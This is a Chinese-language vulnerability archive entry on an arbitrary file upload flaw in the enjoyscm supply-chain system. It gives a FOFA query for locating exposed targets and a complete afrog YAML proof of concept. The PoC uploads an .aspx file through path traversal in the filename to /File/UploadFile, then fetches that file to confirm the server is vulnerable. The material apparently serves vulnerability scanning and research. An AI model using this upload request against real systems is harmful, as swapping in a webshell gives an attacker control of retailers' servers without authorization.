---
title: 'enjoyscm-uploadfile: enjoyscm UploadFile任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: enjoyscm uploadfile
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/enjoyscm-uploadfile.yaml
biupoc_url: https://poc.biu.life/ti/6e7lEXCDOrJIkgWg-KOzURSYtuHVr6H50qdwkamg3NWEz2-p-ILAgdPmpA50zHAqXbsU0L-3l47yG4n5PfD-SI_Ap_-kNsL2poE
references:
- https://blog.csdn.net/m0_49360718/article/details/129210329
- https://www.ddpoc.com/DVB-2023-5422.html
- https://cn-sec.com/archives/tag/enjoyscm
- https://www.ddpoc.com/DVB-2023-4402.html
- https://cn-sec.com/archives/2769140.html
- https://cn-sec.com/archives/1583074.html
- http://www.dptech.com/index.php?m=content&c=index&a=show&catid=192&id=42&type=fd2&fileurl=/uploadfile/2023/0602/20230602032909551.pdf&filename=%E8%AF%B4%E6%98%8E%E4%B9%A6_DP-IPS2000-IPS-R3.1.307
---

# enjoyscm-uploadfile: enjoyscm UploadFile任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6e7lEXCDOrJIkgWg-KOzURSYtuHVr6H50qdwkamg3NWEz2-p-ILAgdPmpA50zHAqXbsU0L-3l47yG4n5PfD-SI_Ap_-kNsL2poE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：enjoyscm uploadfile
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

enjoyscm是国内部分超市使用的一种供应链管理系统。enjoyscm UploadFile参数存在 任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限。fofa: title="供应商网上服务厅"

## PoC

```yaml
id: enjoyscm-uploadfile

info:
  name: enjoyscm UploadFile任意文件上传
  author: zan8in
  severity: high
  verified: true
  description: |-
    enjoyscm是国内部分超市使用的一种供应链管理系统。enjoyscm UploadFile参数存在 任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限。
    fofa: title="供应商网上服务厅"
  tags: enjoyscm,uploadfile
  created: 2024/01/08

set:
  randstr: randomLowercase(5)
  randbody: randomLowercase(28)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /File/UploadFile
      headers:
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}
      body: "\
        --WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"../../../{{randstr}}.aspx\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        hello {{randbody}}\r\n\
        --WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"action\"\r\n\
        \r\n\
        unloadfile\r\n\
        --WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"filepath\"\r\n\
        \r\n\
        \r\n\
        --WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: true
  r1:
    request:
      method: GET
      path: /{{randstr}}.aspx
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_enjoyscm-uploadfile-enjoyscm-uploadfile任意文件上传.yaml`](../../pocs/2025/2025_enjoyscm-uploadfile-enjoyscm-uploadfile任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/enjoyscm-uploadfile.yaml
- https://blog.csdn.net/m0_49360718/article/details/129210329
- https://www.ddpoc.com/DVB-2023-5422.html
- https://cn-sec.com/archives/tag/enjoyscm
- https://www.ddpoc.com/DVB-2023-4402.html
- https://cn-sec.com/archives/2769140.html
- https://cn-sec.com/archives/1583074.html
- http://www.dptech.com/index.php?m=content&c=index&a=show&catid=192&id=42&type=fd2&fileurl=/uploadfile/2023/0602/20230602032909551.pdf&filename=%E8%AF%B4%E6%98%8E%E4%B9%A6_DP-IPS2000-IPS-R3.1.307
